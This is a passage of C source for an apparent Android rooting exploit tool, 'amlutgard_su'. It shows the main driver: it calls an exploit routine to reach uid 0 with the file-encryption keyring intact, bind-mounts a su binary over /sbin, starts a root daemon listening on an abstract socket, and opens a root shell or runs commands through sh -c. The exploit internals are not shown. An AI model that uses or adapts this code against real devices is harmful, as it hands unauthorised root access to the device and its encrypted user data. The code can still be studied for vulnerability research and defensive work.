    fflush(stdout);

    if (cmd_idx > 0 && cmd_idx < argc) {
        /* Re-join the remaining argv words. The shell strips quoting before we
         * run, so "amlutgard_su -c 'a | b'" arrives as ["a","|","b"]; handing the whole
         * tail to sh -c restores the intended pipeline. */
        char cmd[4096];
        size_t off = 0;
        cmd[0] = 0;
        for (int i = cmd_idx; i < argc && off < sizeof(cmd) - 1; i++) {
            int n = snprintf(cmd + off, sizeof(cmd) - off, "%s%s", i > cmd_idx ? " " : "",
                             argv[i]);
            if (n < 0)
                break;
            off += n;
        }
        execl("/system/bin/sh", "sh", "-c", cmd, (char *)0);
        perror("exec");
        return;
    }

    execl("/system/bin/sh", "sh", "-i", (char *)0);
    perror("exec");
}

/* Print the top-level help. `p` is argv[0] so the renamed binary shows its own
 * name. */
/* Fixed help template. The name is intentionally constant rather than derived
 * from argv[0]: this program can be reached as amlutgard_su or (after the bind
 * mount) as /sbin/su, and printing one stable name keeps the two from looking
 * like different tools. */
static void usage(void) {
    fprintf(stderr,
            "usage: amlutgard_su [option] [command]\n"
            "\n"
            "  (none)         start su daemon for su command and enter root shell\n"
            "  -c <cmd>       start su daemon and run <cmd>\n"
            "  -d, --daemon   start su daemon for su command and exit\n"
            "  -s, --stop     stop su daemon\n"
            "  -i, --status   show daemon status\n"
            "  --dry-run      calibrate and self-test\n"
            "  -h, --help     show this help\n"
            "\n"
            "Once the daemon is running, su is available on $PATH, a reboot removes it.\n");
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    install_crash_handler();

    /* Invoked as `su` (a copy of this binary): act as the client only. */
    {
        char tmp[512];
        snprintf(tmp, sizeof tmp, "%s", argv[0]);
        if (!strcmp(basename(tmp), "su"))
            return (argc > 1) ? su_client(argc, argv) : su_client_interactive();
    }

    int cmd_idx = 0;
    int mode; /* 0 = deploy+shell, 1 = deploy+cmd, 2 = dry, 3 = deploy only */
    if (argc < 2) {
        mode = 0;
    } else if (argv[1][0] == 0) {
        /* An empty first argument is not a command; treat it as a mistake so it
         * cannot silently fall through to deployment. */
        fprintf(stderr, "[-] empty option\n\n");
        usage();
        return 1;
    } else if (!strcmp(argv[1], "-h") || !strcmp(argv[1], "--help")) {
        usage();
        return 0;
    } else if (!strcmp(argv[1], "--dry-run")) {
        mode = 2;
    } else if (!strcmp(argv[1], "-d") || !strcmp(argv[1], "--daemon")) {
        mode = 3;
    } else if (!strcmp(argv[1], "-i") || !strcmp(argv[1], "--status")) {
        int fd = su_connect();
        if (fd < 0) {
            printf("root service: DOWN\n");
            return 1;
        }
        close(fd);
        printf("root service: UP  (client: %s)\n", SU_CLIENT);
        return 0;
    } else if (!strcmp(argv[1], "-s") || !strcmp(argv[1], "--stop")) {
        /* No privileges are needed here: the running daemon is root and does the
         * unmount itself, then tells us whether it worked. */
        int fd = su_connect();
        if (fd < 0) {
            printf("root service: already DOWN\n");

            /* Try to clean up in case we happen to have the privilege, then
             * report what is actually true rather than what umount() returned. */
            umount("/sbin");

            switch (sbin_is_mounted()) {
            case 1:
                printf("note: /sbin is still bind-mounted. Likely holders:\n");
                su_explain_busy_sbin();
                printf("note: exit those processes and retry, or reboot\n");
                break;
            case 0:
                printf("note: /sbin is clean (not a mount point)\n");
                break;
            default:
                printf("note: could not read /proc/self/mountinfo; state unknown\n");
                break;
            }
            return 0;
        }
        uint32_t op = SU_OP_STOP;
        if (write_full(fd, &op, 4) != 0) {
            close(fd);
            printf("root service: stop request failed\n");
            return 1;
        }
        unsigned char hdr[5];
        uint32_t st = 1;
        if (read_full(fd, hdr, 5) == 0 && hdr[0] == FR_EXIT) {
            uint32_t len;
            memcpy(&len, hdr + 1, 4);
            if (len == 4)
                read_full(fd, &st, 4);
        }
        close(fd);
        if (st == 0) {
            printf("root service: stopped (/sbin restored)\n");
        } else {
            printf("root service: stopped, but /sbin is still mounted\n"
                   "note: these processes are executing /sbin/su - exit them and retry,\n"
                   "      or simply reboot (which clears the mount anyway):\n");
            su_explain_busy_sbin();
        }
        return 0;
    } else if (!strcmp(argv[1], "-c")) {
        if (argc < 3 || argv[2][0] == 0) {
            fprintf(stderr, "[-] -c needs a non-empty command\n\n");
            usage();
            return 1;
        }
        mode    = 1;
        cmd_idx = 2;
    } else {
        fprintf(stderr, "[-] unknown option: %s\n\n", argv[1]);
        usage();
        return 1;
    }

    int rc = do_exploit(mode == 2 ? 0 : 1);
    if (rc != 0 || mode == 2)
        return rc;

    /* Now uid 0 with the FBE keyring intact. */
    /* Publish `su` on $PATH by bind-mounting a su-only directory over /sbin.
     * No verified partition is written; see the comment on su_mount_over_sbin. */
    switch (su_mount_over_sbin("/data/local/tmp/amlutgard_su")) {
    case 0:
        printf("[+] /sbin is now a bind mount; `su` works from any shell\n");
        break;
    case -3:
        printf("[!] mount over /sbin not permitted on this build -\n"
               "    su is unavailable this boot\n");
        break;
    case -4:
        printf("[!] bind mount verification failed; reverted\n");
        break;
    default:
        /* /data/local/tmp/amlutgard_su may be gone; try our own path once. */
        if (su_mount_over_sbin(argv[0]) == 0) {
            printf("[+] /sbin is now a bind mount; `su` works from any shell\n");
            break;
        }
        printf("[!] could not stage su under /sbin; no su available this boot\n");
        break;
    }

    switch (su_daemonize()) {
    case 0:
        printf("[+] root service started (abstract socket %s)\n", SU_SOCK);
        break;
    case 1:
        printf("[=] root service already running; kept the existing one\n");
        break;
    default:
        fprintf(stderr, "[!] could not start root service\n");
        break;
    }

    if (mode == 3)
        return 0;

    if (mode == 1 && (cmd_idx <= 0 || cmd_idx >= argc || argv[cmd_idx][0] == 0)) {
        fprintf(stderr, "[-] empty command\n");
        return 1;
    }

    become_root_shell(argc, argv, cmd_idx);
    return 0;
}
